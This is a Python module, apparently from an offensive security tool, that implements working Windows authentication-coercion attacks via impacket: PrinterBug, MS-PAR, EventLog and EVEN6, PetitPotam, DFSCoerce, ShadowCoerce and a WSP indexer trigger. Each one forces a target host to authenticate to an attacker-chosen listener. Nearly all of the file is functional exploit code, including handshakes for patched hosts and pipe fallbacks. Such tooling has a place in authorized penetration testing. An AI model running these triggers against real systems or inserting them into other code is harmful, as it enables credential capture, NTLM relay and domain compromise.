"""Coercion triggers.

Fires a single coercion method at a UNC/HTTP target that points back at your
listener. PrinterBug and EventLog ride impacket's maintained NDR helpers;
PetitPotam's EfsRpcOpenFileRaw is defined inline from the public MS-EFSR spec.

A trigger is considered "fired" once the coercion call is dispatched -- these
methods almost always return an RPC error (the path is bogus by design) *after*
the target has already reached out to the listener, so the listener, not the
RPC return code, is the source of truth for whether coercion occurred.

Nothing here relays. The target authenticates to a listener you control, and
that is the end of it.
"""
from __future__ import annotations

from dataclasses import dataclass
from typing import Callable

from impacket.dcerpc.v5 import transport, rprn, even, even6, par
from impacket.dcerpc.v5.rpcrt import DCERPCException
from impacket.dcerpc.v5.ndr import NDRCALL
from impacket.dcerpc.v5.dtypes import WSTR, ULONG, DWORD, NULL
from impacket.uuid import uuidtup_to_bin


# dce.request() resolves "<Request>Response" and "DCERPCSessionError" from the
# request class's own module, so both must live here for our inline NDR calls.
class DCERPCSessionError(DCERPCException):
    def __init__(self, error_string=None, error_code=None, packet=None):
        DCERPCException.__init__(self, error_string, error_code, packet)

from .vectors import by_key, Vector


# --- inline MS-EFSR EfsRpcOpenFileRaw (opnum 0) -----------------------------

class EfsRpcOpenFileRaw(NDRCALL):
    opnum = 0
    structure = (
        ("FileName", WSTR),
        ("Flag", ULONG),
    )


class EfsRpcOpenFileRawResponse(NDRCALL):
    structure = ()  # we never consume it; the call errors on the bogus path


# --- inline MS-DFSNM (DFSCoerce): NetrDfsRemoveStdRoot / AddStdRoot ----------
# The DFS service validates \\ServerName\RootShare, authenticating outbound to
# ServerName. RemoveStdRoot is the default -- it leaves no namespace behind.

class NetrDfsRemoveStdRoot(NDRCALL):
    opnum = 13
    structure = (
        ("ServerName", WSTR),
        ("RootShare", WSTR),
        ("ApiFlags", DWORD),
    )


class NetrDfsRemoveStdRootResponse(NDRCALL):
    structure = ()


class NetrDfsAddStdRoot(NDRCALL):
    opnum = 12
    structure = (
        ("ServerName", WSTR),
        ("RootShare", WSTR),
        ("Comment", WSTR),
        ("ApiFlags", DWORD),
    )


class NetrDfsAddStdRootResponse(NDRCALL):
    structure = ()


# --- inline MS-FSRVP (ShadowCoerce): IsPathSupported / IsPathShadowCopied ----
# The VSS agent resolves the UNC ShareName, authenticating outbound to it.

class IsPathSupported(NDRCALL):
    opnum = 8
    structure = (("ShareName", WSTR),)


class IsPathSupportedResponse(NDRCALL):
    structure = ()


class IsPathShadowCopied(NDRCALL):
    opnum = 9
    structure = (("ShareName", WSTR),)


class IsPathShadowCopiedResponse(NDRCALL):
    structure = ()


# --- MS-FSRVP handshake: GetSupportedVersion (opnum 0) + SetContext (opnum 1) --
# Required by patched hosts before IsPath* calls are accepted.
# handle_t parameters in the IDL are explicit binding handles and are NOT
# marshaled on the wire; only the remaining params appear in NDR.

FSRVP_CTX_BACKUP = 0x00000001

class FsrvpGetSupportedVersion(NDRCALL):
    opnum = 0
    structure = ()  # no [in] params (handle_t is explicit and not marshaled)

class FsrvpGetSupportedVersionResponse(NDRCALL):
    structure = ()  # [out] MinVersion/MaxVersion — we don't consume them

class FsrvpSetContext(NDRCALL):
    opnum = 1
    structure = (('Context', DWORD),)  # handle_t stripped; only Context on wire

class FsrvpSetContextResponse(NDRCALL):
    structure = ()


# --- UNC helpers ------------------------------------------------------------

def build_unc(listener: str, http: bool, http_port: int, marker: str) -> str:
    if http:
        return rf"\\{listener}@{http_port}\{marker}\file"
    return rf"\\{listener}\{marker}\file"


def build_printer_unc(listener: str, http: bool, http_port: int, marker: str) -> str:
    # Printer-name form: share root with trailing separator, matching the
    # reference MS-PAR PoC (\\host\share\).
    if http:
        return rf"\\{listener}@{http_port}\{marker}" + "\\"
    return rf"\\{listener}\{marker}" + "\\"


# --- transport --------------------------------------------------------------

def _bind(target: str, pipe: str, uuid: tuple[str, str], creds) -> "object":
    binding = rf"ncacn_np:{target}[\pipe\{pipe}]"
    rpctransport = transport.DCERPCTransportFactory(binding)
    rpctransport.set_connect_timeout(creds.timeout)
    if hasattr(rpctransport, "set_credentials"):
        rpctransport.set_credentials(
            creds.username, creds.password, creds.domain,
            creds.lmhash, creds.nthash, creds.aes_key,
        )
    if creds.kerberos and hasattr(rpctransport, "set_kerberos"):
        rpctransport.set_kerberos(True, creds.kdc_host)
    dce = rpctransport.get_dce_rpc()
    dce.connect()
    dce.bind(uuidtup_to_bin(uuid))
    return dce


# --- trigger outcome --------------------------------------------------------

@dataclass
class TriggerOutcome:
    fired: bool
    method: str
    pipe: str
    detail: str


# --- handlers ---------------------------------------------------------------

def _fire_printerbug(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    v = by_key("MS-RPRN")
    unc = build_unc(listener, http, http_port, marker)
    dce = _bind(target, "spoolss", v.uuid, creds)
    try:
        resp = rprn.hRpcOpenPrinter(dce, f"\\\\{target}\x00")
        handle = resp["pHandle"]
        method = "RpcRemoteFindFirstPrinterChangeNotificationEx"
        try:
            rprn.hRpcRemoteFindFirstPrinterChangeNotificationEx(
                dce, handle, rprn.PRINTER_CHANGE_ADD_JOB,
                pszLocalMachine=unc + "\x00",
            )
            return TriggerOutcome(True, method, "spoolss", "no error (coercion sent)")
        except DCERPCException as e:
            # expected: the bogus path errors after the callback fires
            return TriggerOutcome(True, method, "spoolss", f"expected rpc error: {e}")
    finally:
        try:
            dce.disconnect()
        except Exception:
            pass


def _fire_eventlog(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    v = by_key("MS-EVEN")
    unc = build_unc(listener, http, http_port, marker)
    dce = _bind(target, "eventlog", v.uuid, creds)
    method = "ElfrOpenBELW"
    try:
        even.hElfrOpenBELW(dce, backupFileName=unc + "\x00")
        return TriggerOutcome(True, method, "eventlog", "no error (coercion sent)")
    except DCERPCException as e:
        return TriggerOutcome(True, method, "eventlog", f"expected rpc error: {e}")
    finally:
        try:
            dce.disconnect()
        except Exception:
            pass


def _fire_petitpotam(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    v = by_key("MS-EFSR")
    unc = build_unc(listener, http, http_port, marker)
    method = "EfsRpcOpenFileRaw"
    last = "no reachable EFSR pipe"
    # EFSR floats across pipes; try each until one binds.
    for pipe in v.pipes:
        try:
            dce = _bind(target, pipe, v.uuid, creds)
        except Exception as e:  # noqa: BLE001
            last = f"{pipe}: bind failed ({e})"
            continue
        try:
            req = EfsRpcOpenFileRaw()
            req["FileName"] = unc + "\x00"
            req["Flag"] = 0
            dce.request(req)
            return TriggerOutcome(True, method, pipe, "no error (coercion sent)")
        except DCERPCException as e:
            return TriggerOutcome(True, method, pipe, f"expected rpc error: {e}")
        except Exception as e:  # noqa: BLE001
            last = f"{pipe}: {e}"
        finally:
            try:
                dce.disconnect()
            except Exception:
                pass
    return TriggerOutcome(False, method, "-", last)


def _fire_dfscoerce(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    v = by_key("MS-DFSNM")
    # DFSNM takes a bare ServerName (the DFS service reaches out to it); the UNC
    # is assembled server-side as \\ServerName\RootShare.
    dce = _bind(target, "netdfs", v.uuid, creds)
    method = "NetrDfsRemoveStdRoot"
    try:
        req = NetrDfsRemoveStdRoot()
        req["ServerName"] = listener + "\x00"
        req["RootShare"] = marker + "\x00"
        req["ApiFlags"] = 0
        dce.request(req)
        return TriggerOutcome(True, method, "netdfs", "no error (coercion sent)")
    except DCERPCException as e:
        return TriggerOutcome(True, method, "netdfs", f"expected rpc error: {e}")
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(True, method, "netdfs", f"post-call: {e}")
    finally:
        try:
            dce.disconnect()
        except Exception:
            pass


def _fire_shadowcoerce(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    v = by_key("MS-FSRVP")
    # FSRVP ShareName must be a share-root UNC (\\host\share), not a file
    # path. The VSS agent validates the path at the share level; a three-
    # component path (\\host\share\file) is rejected before auth fires.
    # This matches the original ShadowCoerce PoC format exactly.
    if http:
        unc = rf"\\{listener}@{http_port}\{marker}"
    else:
        unc = rf"\\{listener}\{marker}"
    try:
        dce = _bind(target, "FssagentRpc", v.uuid, creds)
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(False, "IsPathShadowCopied", "FssagentRpc",
                              f"bind failed ({e}) -- VSS agent likely absent")

    # Handshake: GetSupportedVersion -> SetContext(BACKUP).
    # We run this on a *separate* bind/disconnect cycle. GetSupportedVersion
    # returns [out] MinVersion+MaxVersion bytes that our empty response struct
    # doesn't consume, desynchronising the DCE buffer. A fresh bind for the
    # coercion call gives IsPathShadowCopied a clean pipe state.
    try:
        dce.request(FsrvpGetSupportedVersion())
    except Exception:
        pass
    try:
        req = FsrvpSetContext()
        req["Context"] = FSRVP_CTX_BACKUP
        dce.request(req)
    except Exception:
        pass
    _safe_disconnect(dce)   # done with handshake; drop this connection

    # Rebind on a fresh connection for the actual coercion call.
    try:
        dce = _bind(target, "FssagentRpc", v.uuid, creds)
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(False, "IsPathShadowCopied", "FssagentRpc",
                              f"rebind after handshake failed: {e}")

    # Fire the coercion call — IsPathShadowCopied (opnum 9) first, then
    # IsPathSupported (opnum 8) as fallback. Either resolves the UNC and
    # authenticates outbound to the listener.
    last = "no fsrvp response"
    for cls, name in ((IsPathShadowCopied, "IsPathShadowCopied"),
                      (IsPathSupported, "IsPathSupported")):
        try:
            req = cls()
            req["ShareName"] = unc + "\x00"
            dce.request(req)
            _safe_disconnect(dce)
            return TriggerOutcome(True, name, "FssagentRpc", "no error (coercion sent)")
        except DCERPCException as e:
            _safe_disconnect(dce)
            return TriggerOutcome(True, name, "FssagentRpc", f"expected rpc error: {e}")
        except Exception as e:  # noqa: BLE001
            last = f"{name}: {e}"
    _safe_disconnect(dce)
    return TriggerOutcome(True, "IsPathSupported", "FssagentRpc", f"post-call: {last}")


def _safe_disconnect(dce) -> None:
    try:
        dce.disconnect()
    except Exception:
        pass



def _fire_even6(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    # MS-EVEN6 coercion: EvtRpcOpenLogHandle (opnum 17) with a UNC channel path.
    # The server authenticates outbound when resolving the channel URI.
    v = by_key("MS-EVEN6")
    unc = build_unc(listener, http, http_port, marker)
    dce = _bind(target, "eventlog", v.uuid, creds)
    method = "EvtRpcOpenLogHandle"
    try:
        even6.hEvtRpcOpenLogHandle(dce, unc + "\x00", 1)
        return TriggerOutcome(True, method, "eventlog", "no error (coercion sent)")
    except DCERPCException as e:
        return TriggerOutcome(True, method, "eventlog", f"expected rpc error: {e}")
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(True, method, "eventlog", f"post-call: {e}")
    finally:
        _safe_disconnect(dce)


def _build_par_client_info():
    """Minimal SPLCLIENT_CONTAINER (Level 1) required by RpcAsyncOpenPrinter."""
    info1 = par.SPLCLIENT_INFO_1()
    info1["dwSize"] = 28
    info1["pMachineName"] = NULL
    info1["pUserName"] = NULL
    info1["dwBuildNum"] = 0
    info1["dwMajorVersion"] = 0
    info1["dwMinorVersion"] = 0
    info1["wProcessorArchitecture"] = 0
    client = par.SPLCLIENT_CONTAINER()
    client["Level"] = 1
    client["ClientInfo"]["tag"] = 1
    client["ClientInfo"]["pClientInfo1"] = info1
    return client


def _fire_par(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    # MS-PAR coercion is a single RpcAsyncOpenPrinter(opnum 0) whose pPrinterName
    # is a UNC pointing at the listener -- the spooler resolves it and auths out.
    # We build the request directly against the bound PAR context (the native
    # helper re-targets MSRPC_UUID_WINSPOOL and mandates pClientInfo).
    v = by_key("MS-PAR")
    unc = build_printer_unc(listener, http, http_port, marker)
    dce = _bind(target, "spoolss", v.uuid, creds)
    method = "RpcAsyncOpenPrinter"
    try:
        req = par.RpcAsyncOpenPrinter()
        req["pPrinterName"] = unc + "\x00"
        req["pDatatype"] = NULL
        req["pDevModeContainer"]["cbBuf"] = 0
        req["pDevModeContainer"]["pDevMode"] = NULL
        req["AccessRequired"] = par.SERVER_READ
        req["pClientInfo"] = _build_par_client_info()
        dce.request(req)
        return TriggerOutcome(True, method, "spoolss", "no error (coercion sent)")
    except DCERPCException as e:
        return TriggerOutcome(True, method, "spoolss", f"expected rpc error: {e}")
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(True, method, "spoolss", f"post-call: {e}")
    finally:
        _safe_disconnect(dce)


def _smb_login(target: str, creds) -> "object":
    """Return an authenticated SMBConnection to target."""
    from impacket.smbconnection import SMBConnection
    conn = SMBConnection(target, target, sess_port=445, timeout=creds.timeout)
    if creds.kerberos:
        conn.kerberosLogin(
            creds.username, creds.password, creds.domain,
            creds.lmhash, creds.nthash, creds.aes_key, creds.kdc_host,
        )
    else:
        conn.login(creds.username, creds.password, creds.domain,
                   creds.lmhash, creds.nthash)
    return conn


def _fire_wsp(target, listener, http, http_port, marker, creds) -> TriggerOutcome:
    # MS-WSP coercion: connect to \pipe\MsFteWds, send CPMConnectIn +
    # CPMCreateQueryIn (scope = file:////listener/marker) + CPMDisconnect.
    # The indexer resolves the scope UNC and authenticates outbound to listener.
    # WSP is a raw binary protocol (not DCERPC) over the named pipe; we drive
    # it via SMB FSCTL_PIPE_TRANSCEIVE ioctls, exactly as per RedTeam Pentesting
    # wsp_packets (bundled from RedTeam Pentesting wspcoerce).
    #
    # NOTE: wsearch (Windows Search) is off by default on Windows Server >=2016.
    # The pipe will be absent on those hosts -- pipe_absent is reported, not a
    # trigger failure. This vector is most effective against workstations.
    from impacket.smb3 import FSCTL_PIPE_TRANSCEIVE, SMB2_0_IOCTL_IS_FSCTL, FILE_READ_DATA, FILE_SHARE_READ
    from impacket.smbconnection import SessionError as SMBSessionError
    from .wsp_packets import CPMConnectIn, CPMCreateQueryIn, CPMDisconnect

    method = "CPMCreateQueryIn"
    # Build the listener scope URI: file:////host/share
    scope = f"file:////{listener}/{marker}"

    try:
        smb = _smb_login(target, creds)
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(False, method, "MsFteWds", f"smb auth failed: {e}")

    try:
        tid = smb.connectTree("IPC$")
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(False, method, "MsFteWds", f"IPC$ connect failed: {e}")

    try:
        fid = smb.createFile(tid, "MsFteWds", FILE_READ_DATA, FILE_SHARE_READ)
    except SMBSessionError as e:
        err = e.getErrorString()[0]
        if "OBJECT_NAME_NOT_FOUND" in err or "BAD_NETPATH" in err:
            return TriggerOutcome(False, method, "MsFteWds",
                                  "pipe absent -- Windows Search not running (default on Server >=2016)")
        return TriggerOutcome(False, method, "MsFteWds", f"pipe open failed: {err}")
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(False, method, "MsFteWds", f"pipe open failed: {e}")

    try:
        ioctl = smb._SMBConnection.ioctl
        ioctl(tid, fid, FSCTL_PIPE_TRANSCEIVE, SMB2_0_IOCTL_IS_FSCTL,
              CPMConnectIn("IMPEL", creds.username or "impel").to_bytes(), 0, 40)
        ioctl(tid, fid, FSCTL_PIPE_TRANSCEIVE, SMB2_0_IOCTL_IS_FSCTL,
              CPMCreateQueryIn(scope).to_bytes(), 0, 40)
        ioctl(tid, fid, FSCTL_PIPE_TRANSCEIVE, SMB2_0_IOCTL_IS_FSCTL,
              CPMDisconnect().to_bytes(), 0, 40)
        return TriggerOutcome(True, method, "MsFteWds",
                              f"WSP connect+query sent; scope={scope}")
    except Exception as e:  # noqa: BLE001
        return TriggerOutcome(True, method, "MsFteWds",
                              f"WSP sent (post-send error expected): {e}")
    finally:
        try:
            smb.closeFile(tid, fid)
            smb.disconnectTree(tid)
            smb.logoff()
        except Exception:
            pass


# vector key -> handler. Vectors without a handler are reported as unsupported.
_HANDLERS: dict[str, Callable] = {
    "MS-RPRN":  _fire_printerbug,
    "MS-PAR":   _fire_par,
    "MS-EVEN":  _fire_eventlog,
    "MS-EVEN6": _fire_even6,
    "MS-EFSR":  _fire_petitpotam,
    "MS-DFSNM": _fire_dfscoerce,
    "MS-FSRVP": _fire_shadowcoerce,
    "MS-WSP":   _fire_wsp,
}


def supported() -> list[str]:
    return list(_HANDLERS.keys())


def fire(
    vector_key: str,
    target: str,
    listener: str,
    creds,
    http: bool = False,
    http_port: int = 80,
    marker: str = "impel",
) -> TriggerOutcome:
    handler = _HANDLERS.get(vector_key.upper())
    if handler is None:
        v = by_key(vector_key)
        m = v.methods[0] if v and v.methods else "?"
        return TriggerOutcome(False, m, "-", "trigger not implemented yet")
    try:
        return handler(target, listener, http, http_port, marker, creds)
    except Exception as e:  # noqa: BLE001 - a bad target must not abort the sweep
        v = by_key(vector_key)
        m = v.methods[0] if v and v.methods else "?"
        return TriggerOutcome(False, m, "-", f"bind/transport failed: {e}")
